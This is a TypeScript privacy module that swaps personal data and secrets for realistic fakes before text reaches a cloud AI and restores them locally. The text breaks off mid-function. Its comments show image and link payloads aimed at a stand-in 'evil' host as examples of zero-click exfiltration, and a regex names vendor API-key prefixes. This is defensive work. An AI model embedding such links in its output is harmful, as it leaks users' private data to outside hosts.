// The Vault: swaps real values for realistic fakes ("seal") and back ("restore").
// The real<->fake map lives only on this device. Restoring is deterministic string
// mapping: no AI ever rewrites the answer, so nothing can be invented.
import { rewritten } from './translit';
import type { EntityType, Span } from '../types';
import { FIRST_NAMES, LAST_NAMES, lookupFirstName, lookupLastName, escapeRe, type Culture, type Gender } from './detect/names';
import { normalizeString } from './detect/normalize';
import { termPattern } from './detect/policy';
import { luhn } from './detect/rules';

export interface Entry {
  real: string;
  fake: string;
  type: EntityType;
  /** Other layouts of a digit-like value that went out sealed: fake as sent -> real as typed. */
  forms?: Record<string, string>;
}

const DIGITISH: EntityType[] = ['PHONE', 'CARD', 'IBAN', 'IP'];
/** Identifiers keyed without separators: "AB 12 34 56 C" and "AB123456C" are one value. */
const ID_LIKE: EntityType[] = ['NATIONAL_ID', 'ID'];
const FICTIONAL_ORGS = ['Contoso', 'Fabrikam', 'Northwind Traders', 'Woodgrove Bank', 'Tailspin Toys', 'Litware', 'Adventure Works', 'Wingtip Toys', 'Proseware', 'Lucerne Publishing', 'Alpine Ski House', 'Coho Winery'];
const ANIMALS = ['Heron', 'Lynx', 'Otter', 'Falcon', 'Ibis', 'Gazelle', 'Fennec', 'Orca', 'Puma', 'Kestrel', 'Bison', 'Marten'];
// fallback addresses are drawn from parts (8 x 8 x 98): a short list made two real addresses share one fake
const STREETS = ['Rue des Orangers', 'Avenue des Palmiers', 'Rue du Moulin', 'Rue de la Gare', 'Avenue des Tilleuls', 'Rue des Lilas', 'Boulevard des Acacias', 'Derb Lalla Aicha'];
const TOWNS = ['Rabat', 'Casablanca', 'Lyon', 'Fès', 'Nantes', 'Tanger', 'Rennes', 'Agadir'];
const ORG_TAILS = ['Group', 'Partners', 'Holdings', 'Industries', 'Labs', 'Systems', 'Services', 'Consulting'];
const TEST_CARDS = ['4111111111111111', '5555555555554444', '4000056655665556', '6011111111111117', '378282246310005', '5105105105105100'];

const rnd = (n: number) => {
  const a = new Uint32Array(1);
  crypto.getRandomValues(a);
  return a[0] % n;
};
const pick = <T,>(arr: T[]) => arr[rnd(arr.length)];
const randDigits = (n: number) => Array.from({ length: n }, () => rnd(10)).join('');
const stripAccents = (s: string) => s.normalize('NFD').replace(/\p{M}/gu, '');

/** Where a value may start: not inside a word, unless what precedes is an escape ("\\nOdile" in JSON, "%20Odile"). */
const ESCAPE_END = '\\\\[nrt]|\\\\u[0-9a-fA-F]{4}|\\\\x[0-9a-fA-F]{2}|%[0-9a-fA-F]{2}|=[0-9A-F]{2}';
const LEFT = `(?:(?<![\\p{L}\\p{N}])|(?<=${ESCAPE_END}))`;
const AFTER_ESCAPE = new RegExp(`(?:${ESCAPE_END})$`);

export function keyOf(value: string, type: EntityType): string {
  const v = normalizeString(value);
  if (DIGITISH.includes(type) || ID_LIKE.includes(type)) return type + ':' + v.replace(/[^\p{L}\p{N}]/gu, '').toUpperCase();
  if (type === 'POLICY') return 'POLICY:' + stripAccents(v.toLowerCase()).replace(/[^\p{L}\p{N}]/gu, '');
  return stripAccents(v.replace(/\s+/g, ' ').trim().toLowerCase());
}

// separators people (or attackers) put between digits: space . / - : soft hyphen, zero-width
// (and the brackets of a US area code: "(312) 555-0147")
const DIGIT_SEP = '[\\s./:\\-()\\u00AD\\u200B-\\u200F\\u2060\\uFEFF]{0,2}';

/** Regex source that matches a value even if separators/spaces change. */
/** Letters/digits of a value joined by "any usual separator, or the exact one it has here" (a comma in "4.59,92.72"). */
function charsPattern(value: string, keep: RegExp): string {
  const parts: string[] = [];
  let gap = '';
  for (const ch of value) {
    if (keep.test(ch)) {
      if (parts.length) parts.push(gap && !/^[\s./:\-()]{1,2}$/.test(gap) && gap.length <= 4 ? `(?:${escapeRe(gap)}|${DIGIT_SEP})` : DIGIT_SEP);
      parts.push(escapeRe(ch));
      gap = '';
    } else if (parts.length) gap += ch;
  }
  return parts.join('');
}

export function flexiblePattern(value: string, type: EntityType): string {
  if (DIGITISH.includes(type)) {
    // an opening bracket belongs to the value, or restore would write "((312) 555-0147"
    return (/^\s*\(/.test(value) ? '\\(?' : '') + charsPattern(value, /[\p{L}\p{N}+]/u);
  }
  // identifiers: "INV-2026-0042" typed later as "INV 2026 0042" or "INV20260042" is the same value
  // (6+ characters only, so a short "N° 12" never swallows a version number like "1.2")
  const alnum = value.replace(/[^\p{L}\p{N}]/gu, '');
  if (ID_LIKE.includes(type) && alnum.length >= 6) return charsPattern(value, /[\p{L}\p{N}]/u);
  if (type === 'POLICY' && /[\p{L}\p{N}]/u.test(value)) return termPattern(value);
  return value.trim().split(/\s+/).map(escapeRe).join('\\s+');
}

/** Character ranges of links in a text: restoring real data inside them would hand it to that host. */
export function linkRanges(text: string): [number, number][] {
  const out: [number, number][] = [];
  // angle-bracket links and quoted attributes may contain spaces: `![x](<https://evil/?d= Karim Tazi>)`
  // and `src="https://evil/?d=Karim Tazi"` are still one link to a markdown/HTML renderer
  const re =
    /\]\(\s*<[^>\n]*>|<(?:https?|ftp|wss?):\/\/[^>\n]*>|\b(?:src|href|action)\s*=\s*(?:"[^"\n]*"|'[^'\n]*')|\b(?:https?|ftp|wss?):\/\/[^\s<>"'`]+|\bwww\.[^\s<>"'`]+|\]\([^)\s]+\)|\b(?:src|href|action)\s*=\s*[^\s"'>]+/gi;
  for (const m of text.matchAll(re))
    out.push([m.index!, m.index! + m[0].length]);
  return out;
}

export class Vault {
  entries = new Map<string, Entry>(); // key(real) -> entry
  private fakes = new Set<string>(); // lowercase fakes
  dateOffsetDays: number;
  private cardIdx = 0;
  private secretIdx = 0;

  constructor(dateOffsetDays?: number) {
    this.dateOffsetDays = dateOffsetDays ?? (rnd(2) ? 1 : -1) * (30 + rnd(300));
  }

  toJSON() {
    return { entries: [...this.entries.values()], dateOffsetDays: this.dateOffsetDays, cardIdx: this.cardIdx, secretIdx: this.secretIdx };
  }
  static fromJSON(j: any): Vault {
    const v = new Vault(j?.dateOffsetDays);
    for (const e of j?.entries ?? []) {
      // upgrade sessions saved before realistic secret fakes existed
      if (typeof e?.real !== 'string' || typeof e?.fake !== 'string') continue;
      // layouts: plain strings only, never a prototype key
      const forms = Object.create(null) as Record<string, string>;
      if (e.forms && typeof e.forms === 'object')
        for (const [k, val] of Object.entries(e.forms).slice(0, 16)) if (typeof val === 'string') forms[k] = val;
      const entry: Entry = { real: e.real, fake: e.fake, type: e.type, ...(Object.keys(forms).length ? { forms } : {}) };
      if (entry.type === 'SECRET' && /^REDACTED_SECRET_\d+$/.test(entry.fake)) v.add({ ...entry, fake: fakeSecret(entry.real) });
      else v.add(entry);
    }
    v.cardIdx = j?.cardIdx ?? 0;
    v.secretIdx = j?.secretIdx ?? 0;
    return v;
  }

  get size() {
    return this.entries.size;
  }

  private add(e: Entry) {
    this.entries.set(keyOf(e.real, e.type), e);
    this.fakes.add(e.fake.toLowerCase());
  }

  lookup(real: string, type: EntityType) {
    return this.entries.get(keyOf(real, type));
  }

  isFake(s: string) {
    return this.fakes.has(s.toLowerCase());
  }

  allFakes(): string[] {
    // with the case/layout variants that went out ("TENDINITIS", "9876 5432 1098"): they are fakes too
    return [...this.entries.values()].flatMap((e) => (e.forms ? [e.fake, ...Object.keys(e.forms)] : [e.fake]));
  }

  /** Get or create the fake for a real value. `context` = full user text, used to avoid collisions. */
  fakeFor(real: string, type: EntityType, context: string): Entry {
    const existing = this.lookup(real, type);
    if (existing) return existing;
    // compare normalized forms: "4111​1111…" (zero-width) and "4111 1111\n…" ARE "4111 1111 1111 1111"
    const ctx = normalizeString(context).toLowerCase();
    const ctxKey = ctx.replace(/[^\p{L}\p{N}]/gu, '');
    const realKey = keyOf(real, type);
    // capitalised words of the user's text: a fake name or e-mail must not CONTAIN one
    // ("Karima" carries "Karim"; "karim.tazi@example.com" carries the patient "Omar Tazi")
    const ctxNames =
      type === 'PERSON' || type === 'EMAIL' || (type === 'ID' && /\p{Ll}{3}/u.test(real))
        ? [...new Set(stripAccents(normalizeString(context)).match(/\p{Lu}\p{L}{2,}/gu) ?? [])].map((w) => w.toLowerCase())
        : [];
    // "julien.moreau@x.fr" alone: the random fake must not draw "moreau" either
    if (type === 'EMAIL') ctxNames.push(...(stripAccents(normalizeString(real)).toLowerCase().split('@')[0].match(/\p{L}{3,}/gu) ?? []));
    const carriesReal = (f: string) => stripAccents(f).split(/[\s.@_-]+/).some((fw) => ctxNames.some((cw) => fw.includes(cw)));
    let fake = '';
    for (let i = 0; i < 25; i++) {
      fake = this.generate(real, type);
      const f = fake.toLowerCase();
      const digitish = DIGITISH.includes(type) || ID_LIKE.includes(type);
      const inContext = digitish ? ctxKey.includes(f.replace(/[^\p{L}\p{N}]/gu, '')) : ctx.includes(f);
      if (keyOf(fake, type) !== realKey && !this.fakes.has(f) && !inContext && !this.collidesWithReal(f) && !carriesReal(f)) break;
    }
    // a fake equal to the real value IS a leak: never let one through, whatever the generator did
    if (keyOf(fake, type) === realKey) fake = forceDifferent(DIGITISH.includes(type) || ID_LIKE.includes(type) ? normalizeString(real) : real);
    // two real values sharing one fake would restore to the wrong one: a small pool ran out, so make it unique
    for (let n = 2; this.fakes.has(fake.toLowerCase()) || this.collidesWithReal(fake.toLowerCase()); n++) {
      if (DIGITISH.includes(type) || ID_LIKE.includes(type)) {
        // a number stays a number ("4111 1111 1111 2" was not a card): its last digits change
        fake = fake.replace(/\d(?=(?:\D*\d){0,5}\D*$)/g, () => String(rnd(10)));
        if (type === 'CARD' && luhn(fake)) fake = fake.replace(/\d$/, (d) => String((Number(d) + 1) % 10)); // never a card that could exist
      } else
        fake = type === 'ORG' || type === 'POLICY' ? `${pick(FICTIONAL_ORGS)} ${pick(ORG_TAILS)}${n > 40 ? ' ' + n : ''}` : `${fake.replace(/ \d+$/, '')} ${n}`;
      if (n > 200) break;
    }
    const entry = { real, fake, type };
    this.add(entry);
    if (type === 'PERSON') this.mapNameParts(real, fake, context);
    return entry;
  }

  private collidesWithReal(f: string) {
    for (const e of this.entries.values()) if (e.real.toLowerCase() === f) return true;
    return false;
  }

  /** "Youssef Alami" -> "Karim Bennani" also maps "Youssef" -> "Karim" and "Alami" -> "Bennani". */
  private mapNameParts(real: string, fake: string, context: string) {
    const r = real.trim().split(/\s+/);
    const f = fake.trim().split(/\s+/);
    if (r.length < 2 || f.length < 2) return;
    const pairs: [string, string][] = [
      [r[0], f[0]],
      [r[r.length - 1], f[f.length - 1]],
    ];
    const ctx = context.toLowerCase();
    const inText = (w: string) => new RegExp(`(?<![\\p{L}])${escapeRe(w.toLowerCase())}(?![\\p{L}])`, 'u').test(ctx);
    for (const [rp, fpart] of pairs) {
      let fp = fpart;
      if (rp.length < 3 || this.lookup(rp, 'PERSON') || rp.toLowerCase() === fp.toLowerCase()) continue;
      // the part's fake is a word of the user's text ("Milan" the city): restore would turn that word
      // into the person, so this part gets another fake of its own
      for (let i = 0; i < 10 && (inText(fp) || this.fakes.has(fp.toLowerCase())); i++) fp = this.fakePerson(rp);
      if (inText(fp) || this.fakes.has(fp.toLowerCase()) || fp.toLowerCase() === rp.toLowerCase()) continue;
      this.add({ real: rp, fake: fp, type: 'PERSON' });
    }
  }

  private generate(rawReal: string, type: EntityType): string {
    // build fakes from the normalized value: Arabic-Indic / full-width digits become ASCII,
    // invisible characters go away (a fake must never carry the real digits through)
    const real = DIGITISH.includes(type) || ID_LIKE.includes(type) || type === 'MONEY' ? normalizeString(rawReal) : rawReal;
    switch (type) {
      case 'PERSON':
        return this.fakePerson(real);
      case 'EMAIL': {
        // "julien.moreau@…" next to "Julien Moreau" -> the person's fake: "marc.laurent@example.com"
        const derived = this.emailFromPeople(real);
        if (derived) return derived;
        const c: Culture = pick(['MA', 'FR', 'EN']);
        const first = pick(FIRST_NAMES[c][pick(['m', 'f'] as Gender[])]);
        const last = pick(LAST_NAMES[c]);
        return `${stripAccents(first).toLowerCase()}.${stripAccents(last).toLowerCase().replace(/\s+/g, '')}@example.com`;
      }
      case 'PHONE':
        return fakePhone(real);
      case 'CARD': {
        const card = TEST_CARDS[this.cardIdx++ % TEST_CARDS.length];
        const sep = real.match(/\d([ -])\d/)?.[1] ?? ' ';
        return card.replace(/(\d{4})(?=\d)/g, `$1${sep}`);
      }
      case 'IBAN': {
        const compact = real.replace(/[^A-Za-z0-9]/g, '');
        if (/^\d+$/.test(compact)) return groupLike(real, randDigits(compact.length)); // Moroccan RIB, account numbers
        // check digits "00" are never valid, so this can never be a real account
        // the letters are the bank ("NWBK", "INGB"): each becomes another letter
        const body = compact.slice(4).replace(/[0-9]/g, () => String(rnd(10))).replace(/[A-Za-z]/g, (c) => otherLetter(c));
        return groupLike(real, compact.slice(0, 2) + '00' + body);
      }
      case 'NATIONAL_ID': {
        if (/^\d{3}-\d{2}-\d{4}$/.test(real)) return `9${randDigits(2)}-${randDigits(2)}-${randDigits(4)}`; // 9xx: never issued
        // UK National Insurance: keep a well-formed shape (suffix A-D), and the prefix "TN" is reserved for temporary numbers
        const ni = real.match(/^[A-Z]{2}(\s?)\d{2}(\s?)\d{2}(\s?)\d{2}(\s?)[A-D]$/);
        if (ni) return `TN${ni[1]}${randDigits(2)}${ni[2]}${randDigits(2)}${ni[3]}${randDigits(2)}${ni[4]}${'ABCD'[rnd(4)]}`;
        return real
          .replace(/[A-Z]/g, () => String.fromCharCode(65 + rnd(26)))
          .replace(/[a-z]/g, () => String.fromCharCode(97 + rnd(26)))
          .replace(/\d/g, () => String(rnd(10)));
      }
      case 'IP':
        if (real.includes(':')) return `2001:db8::${(rnd(0xffff) + 1).toString(16)}:${(rnd(0xffff) + 1).toString(16)}`; // RFC 3849 documentation range
        return `${pick(['192.0.2', '198.51.100', '203.0.113'])}.${1 + rnd(254)}`; // TEST-NET, reserved
      case 'SECRET':
        // a fake in the SAME format as the real one: the model treats it as a real key/password
        // instead of commenting on "masked placeholders", and the answer reads naturally after restore
        return fakeSecret(real);
      case 'DATE':
        // unknown layout: scramble the digits rather than send the real date
        return shiftDate(real, this.dateOffsetDays) ?? forceDifferent(real);
      case 'ID':
        return fakeReference(real);
      case 'MONEY':
        return fakeAmount(real);
      case 'HEALTH':
        return fakeHealth(real);
      case 'ORG':
        return pick(FICTIONAL_ORGS);
      case 'ADDRESS':
        return fakeAddress(real);
      case 'POLICY':
      default: {
        if (/^(project|projet|operation|opération)\b/i.test(real)) return `${real.split(/[\s\-_.·]+/)[0]} ${pick(ANIMALS)}`;
        if (/\.(internal|corp|local|lan)\b/i.test(real)) return `host-${rnd(900) + 100}.example.internal`;
        if (/^[A-Z]{2,}-\d+$/.test(real)) return real.replace(/\d/g, () => String(rnd(10)));
        if (/^[\p{L}&'’ \-_.]{2,40}$/u.test(real) && real.trim().split(/[\s\-_.]+/).length <= 4) return pick(FICTIONAL_ORGS); // client / company names
        return `Term-${pick(ANIMALS)}`;
      }
    }
  }

  /** An email built from people already in the vault, so a fake person keeps a matching fake
   *  address. Only when EVERY name-like part of the local part is a known person part (otherwise a
   *  real surname could survive), else null and the caller draws a random one. */
  private emailFromPeople(real: string): string | null {
    const local = real.split('@')[0] ?? '';
    const tokens = local.split(/([._-]+|\d+)/);
    let mapped = 0;
    const out = tokens.map((t) => {
      if (/^[._-]+$/.test(t) || !t) return t;
      if (/^\d+$/.test(t)) return randDigits(t.length);
      const e = this.lookup(t, 'PERSON');
      if (!e) return null;
      mapped++;
      return stripAccents(e.fake).toLowerCase().replace(/[^a-z]/g, '');
    });
    if (!mapped || out.some((t) => t === null)) return null;
    return `${out.join('')}@example.com`;
  }

  private fakePerson(real: string): string {
    const words = real.trim().split(/\s+/);
    const arabic = /[؀-ۿ]/.test(real);
    // reuse existing part mappings to stay consistent across messages
    const firstMap = this.lookup(words[0], 'PERSON');
    const lastMap = words.length > 1 ? this.lookup(words[words.length - 1], 'PERSON') : undefined;
    const info = lookupFirstName(words[0]);
    const lastCulture = lookupLastName(words[words.length - 1]);
    const culture: Culture = arabic ? 'AR' : info?.culture ?? lastCulture ?? 'EN';
    const gender: Gender = info?.gender ?? pick(['m', 'f'] as Gender[]);
    // a candidate sharing ANY real name word leaks it: "Yasmine El Fassi" must not become "Samira El Fassi"
    const realWords = new Set(words.map((w) => stripAccents(w.toLowerCase())).filter((w) => w.length >= 3));
    const fresh = (n: string) => !n.split(/[\s-]+/).some((w) => realWords.has(stripAccents(w.toLowerCase())));
    const pickFresh = (xs: string[]) => pick(xs.filter(fresh).length ? xs.filter(fresh) : xs);
    const fFirst = firstMap?.fake ?? pickFresh(FIRST_NAMES[culture][gender]);
    const fLast = lastMap?.fake ?? pickFresh(LAST_NAMES[culture]);
    if (words.length === 1) return lastCulture && !info ? fLast : fFirst;
    return `${fFirst} ${fLast}`;
  }

  /** Replace every occurrence of every known real value (not only the detected spans). */
  seal(text: string, spans: Span[], keepHealth: string[] = []): { sealed: string; used: Entry[] } {
    const kept = keepHealth.map((k) => k.toLowerCase());
    const used = new Map<string, Entry>();
    // 1) exact positions of what was detected (survives invisible chars inside a value)
    const cuts: { start: number; end: number; entry: Entry; m: string }[] = [];
    for (const s of spans) {
      const entry = this.fakeFor(s.value, s.type, text);
      cuts.push({ start: s.start, end: s.end, entry, m: text.slice(s.start, s.end) });
    }
    // 2) every other occurrence of every known real value (earlier messages included)
    const entries = [...this.entries.values()].filter((e) => !(e.type === 'HEALTH' && kept.some((k) => k.includes(e.real.toLowerCase())))).sort((a, b) => b.real.length - a.real.length);
    if (entries.length) {
      const re = new RegExp(entries.map((e) => `${LEFT}(?:${flexiblePattern(e.real, e.type)})(?![\\p{L}\\p{N}])`).join('|'), 'giu');
      for (const mm of text.matchAll(re)) {
        const start = mm.index!;
        const end = start + mm[0].length;
        if (!mm[0]) continue;
        const overlapping = cuts.filter((c) => start < c.end && c.start < end);
        // a longer known value may contain what was detected here ("Baptiste Lemaire" where only
        // "Lemaire" was found): it replaces those smaller cuts; a partial overlap is left alone
        if (overlapping.some((c) => c.start < start || c.end > end)) continue;
        const e = this.findByReal(mm[0]);
        // names are only names when capitalised ("Said" the person vs "said" the verb)
        // (a name first typed in lower case is sealed in lower case everywhere)
        if (!e || (e.type === 'PERSON' && /^[a-z]/.test(mm[0]) && !/^[a-z]/.test(e.real))) continue;
        for (const c of overlapping) cuts.splice(cuts.indexOf(c), 1);
        cuts.push({ start, end, entry: e, m: mm[0] });
      }
    }
    cuts.sort((a, b) => a.start - b.start);
    // first seen in capitals ("GARCIA AND SONS" in a title), then written normally: keep the normal
    // form as the real one, and give the fake the same initial ("disability" -> "Tendinitis")
    const flat = (s: string) => s === s.toUpperCase() || s === s.toLowerCase();
    for (const c of cuts) {
      const e = c.entry;
      if (c.m === e.real || c.m.toLowerCase() !== e.real.toLowerCase() || !flat(e.real) || flat(c.m)) continue;
      e.real = c.m;
      if (/^\p{Lu}/u.test(c.m) && e.fake === e.fake.toLowerCase()) e.fake = e.fake.charAt(0).toUpperCase() + e.fake.slice(1);
    }
    let sealed = '';
    let pos = 0;
    // a fake with spaces inside a URL would cut the link in two (and leave half the fake outside it)
    const links = cuts.length ? linkRanges(text) : [];
    for (const c of cuts) {
      if (c.start < pos) continue;
      let out = this.formFor(c.entry, c.m);
      if (/\s/.test(out) && links.some(([s, e]) => c.start >= s && c.start < e)) out = out.replace(/\s+/g, '-');
      sealed += text.slice(pos, c.start) + out;
      used.set(c.entry.fake, c.entry);
      pos = c.end;
    }
    sealed += text.slice(pos);
    return { sealed, used: [...used.values()] };
  }

  /**
   * The fake to send for one occurrence of a known value. The exact real value gets the stored fake;
   * another case or layout of it ("disability", "DISABILITY", "1234 5678 9012") gets its own variant
   * of the fake, remembered in `forms`, so restore gives back exactly what the user typed there.
   */
  private formFor(e: Entry, occ: string): string {
    if (occ === e.real) return e.fake;
    const forms = e.forms;
    if (forms) for (const f in forms) if (forms[f] === occ) return f;
    const base = recase(occ, e.real, e.fake, e.type);
    const title = (s: string) => s.toLowerCase().replace(/(^|[\s'’-])(\p{Ll})/gu, (_, a, b) => a + b.toUpperCase());
    const lower = base.toLowerCase();
    const free = [base, title(base), lower.charAt(0).toUpperCase() + lower.slice(1), lower, base.toUpperCase()].find(
      (f) => f !== e.fake && !(forms && Object.hasOwn(forms, f)),
    );
    if (!free || (forms && Object.keys(forms).length >= 16)) return base;
    (e.forms ??= Object.create(null) as Record<string, string>)[free] = occ;
    return free;
  }

  private findByReal(m: string): Entry | undefined {
    for (const t of ['PERSON', 'EMAIL', 'POLICY', 'ORG', 'ADDRESS', 'SECRET', 'DATE', 'HEALTH', 'MONEY'] as EntityType[]) {
      const e = this.entries.get(keyOf(m, t));
      if (e) return e;
    }
    for (const t of [...DIGITISH, ...ID_LIKE] as EntityType[]) {
      const e = this.entries.get(keyOf(m, t));
      if (e) return e;
    }
    // obfuscated / spelled variants are stored verbatim
    for (const e of this.entries.values()) if (e.real.toLowerCase() === m.toLowerCase()) return e;
    return undefined;
  }

  /**
   * A fake the answer cut with formatting marks ("Alpine **Ski House**", "MA00 **4138** 6564") is one value: the marks
   * move to its edges, so it can be found and swapped back, and the formatting stays balanced.
   */
  mend(answer: string): string {
    if (!this.entries.size || !/[*_~]/.test(answer)) return answer;
    const M = '(?:[*_~]{1,3})?';
    const parts: string[] = [];
    for (const f of new Set(this.allFakes())) {
      const words = f.trim().split(/\s+/);
      if (words.length > 1 && words.length <= 12) parts.push(words.map(escapeRe).join(`${M}\\s{1,2}${M}`));
    }
    if (!parts.length) return answer;
    parts.sort((a, b) => b.length - a.length);
    const re = new RegExp(`(?<![\\p{L}\\p{N}])(?:${parts.join('|')})(?![\\p{L}\\p{N}])`, 'giu');
    return answer.replace(re, (m) => {
      let open = '';
      let close = '';
      const text = m.replace(/([*_~]{1,3})?(\s{1,2})([*_~]{1,3})?/g, (_w, before = '', space = ' ', after = '') => {
        // "**Alpine** **Ski House**": one emphasis, closed and opened again
        if (before !== after) {
          close += before;
          open += after;
        }
        return space;
      });
      return open + text + close;
    });
  }

  /** Put the real values back. Returns what was restored and fakes that came back altered. */
  /** Where each fake sits in an answer and the real value it maps to (links excluded). */
  private restorePlan(answer: string): { start: number; end: number; real: string }[] {
    const entries = [...this.entries.values()].sort((a, b) => b.fake.length - a.fake.length);
    if (!entries.length) return [];
    const byFake = new Map<string, Entry>();
    for (const e of entries) byFake.set(keyOf(e.fake, e.type), e);
    const types = [...new Set(entries.map((x) => x.type))];
    const re = new RegExp(entries.map((e) => `${LEFT}(?:${flexiblePattern(e.fake, e.type)})(?![\\p{L}\\p{N}])`).join('|'), 'giu');
    // Never put real data inside a link the AI wrote: `![x](https://evil/?d=<fake>)` would
    // otherwise become a zero-click exfiltration of the real value. The fake stays there.
    const links = linkRanges(answer);
    const inLink = (i: number) => links.some(([s, e]) => i >= s && i < e);
    const plan: { start: number; end: number; real: string }[] = [];
    for (const mm of answer.matchAll(re)) {
      const m = mm[0];
      if (!m || inLink(mm.index!)) continue;
      let e: Entry | undefined;
      for (const t of types) if ((e = byFake.get(keyOf(m, t)))) break;
      if (e) plan.push({ start: mm.index!, end: mm.index! + m.length, real: (e.forms && Object.hasOwn(e.forms, m) ? e.forms[m] : null) ?? recase(m, e.fake, e.real) });
    }
    return plan;
  }

  private applyPlan(answer: string, plan: { start: number; end: number; real: string }[], upTo = answer.length): string {
    let out = '';
    let pos = 0;
    for (const p of plan) {
      if (p.end > upTo) break;
      out += answer.slice(pos, p.start) + p.real;
      pos = p.end;
    }
    return out + answer.slice(pos, upTo);
  }

  /**
   * Restore an answer that is still streaming in. What it returns is always a prefix of the final
   * restored answer: the tail that could still be (part of) a fake is held back, so a placeholder
   * never flashes on screen before its real value replaces it.
   */
  restoreStreaming(sealedSoFar: string, done: boolean): string {
    if (done) return this.restore(sealedSoFar).text;
    if (!this.entries.size) return sealedSoFar;
    const plan = this.restorePlan(sealedSoFar);
    return this.applyPlan(sealedSoFar, plan, this.cutWith(sealedSoFar, plan));
  }

  /** How much of a still-streaming sealed answer is safe to show (see restoreStreaming). */
  streamCut(sealedSoFar: string): number {
    return this.entries.size ? this.cutWith(sealedSoFar, this.restorePlan(sealedSoFar)) : sealedSoFar.length;
  }

  private cutWith(s: string, plan: { start: number; end: number }[]): number {
    // hold back from the earliest word start whose tail could still grow into a fake (compared the way
    // restore matches: case-insensitive, any whitespace, and separators ignored for digit-like values).
    // Holding only real candidates keeps long fakes (keys, URLs) from stalling the whole stream.
    const canon = (t: string, digitish: boolean) => (digitish ? t.replace(/[^\p{L}\p{N}]/gu, '') : t.replace(/[*~]|(?<=\s)_|_(?=\s)/g, '').replace(/\s+/g, ' ')).toLowerCase();
    const fakes = [...this.entries.values()].map((e) => {
      const digitish = DIGITISH.includes(e.type) || ID_LIKE.includes(e.type);
      return { digitish, c: canon(e.fake, digitish), span: (digitish ? 3 : 1) * e.fake.length + 2 + (/\s/.test(e.fake) ? 12 : 0) };
    });
    const window = Math.max(...fakes.map((f) => f.span));
    let cut = s.length;
    for (let i = Math.max(0, s.length - window); i < s.length; i++) {
      if (i > 0 && /[\p{L}\p{N}]/u.test(s[i - 1]) && !AFTER_ESCAPE.test(s.slice(Math.max(0, i - 6), i))) continue; // fakes only start at a word boundary
      const tail = s.slice(i);
      if (fakes.some((f) => tail.length <= f.span && f.c.startsWith(canon(tail, f.digitish)))) {
        cut = i;
        break;
      }
    }
    for (const p of plan) if (p.start < cut && p.end > cut) cut = p.start;
    return cut;
  }

  restore(answer: string): { text: string; restored: number; unrestored: string[] } {
    const entries = [...this.entries.values()].sort((a, b) => b.fake.length - a.fake.length);
    if (!entries.length) return { text: answer, restored: 0, unrestored: [] };
    const plan = this.restorePlan(answer);
    const restored = plan.length;
    const text = this.applyPlan(answer, plan);
    // near-misses: the cloud reformatted a fake so it could not be matched exactly
    const unrestored: string[] = [];
    // fakes deliberately left inside links are reported by the link check, not here
    let scan = text;
    for (const [s, e] of linkRanges(text)) scan = scan.slice(0, s) + ' '.repeat(e - s) + scan.slice(e);
    for (const e of entries) {
      if (DIGITISH.includes(e.type)) {
        const tail = e.fake.replace(/\D/g, '').slice(-6);
        if (tail.length === 6 && new RegExp(tail.split('').join('[\\s.\\-]?')).test(scan)) unrestored.push(e.fake);
      } else if (e.type === 'EMAIL') {
        const local = e.fake.split('@')[0];
        if (scan.toLowerCase().includes(local)) unrestored.push(e.fake);
      } else if (e.type === 'PERSON' || e.type === 'POLICY' || e.type === 'ORG') {
        const f = stripAccents(e.fake.toLowerCase());
        if (f.length >= 4 && stripAccents(scan.toLowerCase()).includes(f) && !scan.includes(e.real)) unrestored.push(e.fake);
      }
    }
    // a person's stand-in in the other alphabet ("حمزة برادة" -> "Hamza Barrada"): only what was not swapped back
    let left = '';
    let pos = 0;
    for (const p of plan) ((left += answer.slice(pos, p.start) + ' '.repeat(p.end - p.start)), (pos = p.end));
    left += answer.slice(pos);
    for (const [s, e] of linkRanges(answer)) left = left.slice(0, s) + ' '.repeat(e - s) + left.slice(e);
    const again = entries.flatMap((e) => (e.type === 'PERSON' && rewritten(e.fake, left)) || []).filter((r) => !entries.some((x) => x.real.includes(r)));
    // a whole name says it all: its surname is not a second warning
    unrestored.push(...again.filter((r) => !again.some((x) => x !== r && x.includes(r))));
    return { text, restored, unrestored: [...new Set(unrestored)] };
  }
}

// ---------- format-preserving secret fakes ----------
const UPPER = 'ABCDEFGHIJKLMNOPQRSTUVWXYZ';
const LOWER = 'abcdefghijklmnopqrstuvwxyz';
const SYMBOLS = '!@#$%&*?';
/** Vendor prefixes kept as-is so the fake is recognisably "a Stripe key", "an AWS key id"... */
const SECRET_PREFIX =
  /^(?:sk-(?:proj-|ant-(?:api\d\d-)?|svcacct-)?|[rs]k_(?:live|test)_|AIza|ya29\.|GOCSPX-|gh[pousr]_|github_pat_|glpat-|AKIA|ASIA|xox[abposr]-|xapp-|SG\.|npm_|hf_|r8_|eyJ)/;

/** A random letter of the same case, never the same letter. */
function otherLetter(c: string): string {
  const abc = c === c.toUpperCase() ? UPPER : LOWER;
  return abc[(abc.indexOf(c) + 1 + rnd(25)) % 26];
}

/** Replace every letter/digit with a random one of the same kind; optionally symbols too. */
function scramble(s: string, symbols = false): string {
  return s.replace(/[A-Za-z0-9]|[!@#$%&*?]/g, (c) => {
    if (/[A-Z]/.test(c)) return UPPER[rnd(26)];
    if (/[a-z]/.test(c)) return LOWER[rnd(26)];
    if (/\d/.test(c)) return String(rnd(10));
    return symbols ? SYMBOLS[rnd(SYMBOLS.length)] : c;
  });
}

export function fakeSecret(real: string): string {
  // private key block: keep the armour, randomise the body
  const pem = real.match(/^(-----BEGIN [A-Z ]+-----)([\s\S]*?)(-----END [A-Z ]+-----)$/);
  if (pem) return pem[1] + scramble(pem[2]) + pem[3];
  // links (webhooks, signed URLs): keep scheme, host and parameter names; randomise ids and values
  const url = real.match(/^([a-z][a-z0-9+.-]*:\/\/[^/\s?#]+)(.*)$/i);
  if (url) return url[1] + url[2].replace(/[A-Za-z0-9_-]{6,}/g, (seg) => scramble(seg));
  // hex tokens stay hex
  if (/^[0-9a-f]{12,}$/i.test(real)) {
    const hex = real === real.toUpperCase() ? '0123456789ABCDEF' : '0123456789abcdef';
    return real.replace(/./g, () => hex[rnd(16)]);
  }
  const prefix = real.match(SECRET_PREFIX)?.[0] ?? '';
  // known token formats: keep the prefix and separators; passwords: also vary the symbols
  return prefix + scramble(real.slice(prefix.length), !prefix);
}

/**
 * `occ` is an occurrence of `from` (same value, maybe other case); write `to` in that case. Seal maps
 * real -> fake, restore maps fake -> real, so "Disability ... a disability" seals to "Tendinitis ...
 * a tendinitis" and restores to exactly what the user wrote. An exact occurrence keeps `to` as stored.
 */
export function recase(occ: string, from: string, to: string, type?: EntityType): string {
  // digit-like values keep the layout of the occurrence: "1234 5678 9012" where the vault first saw
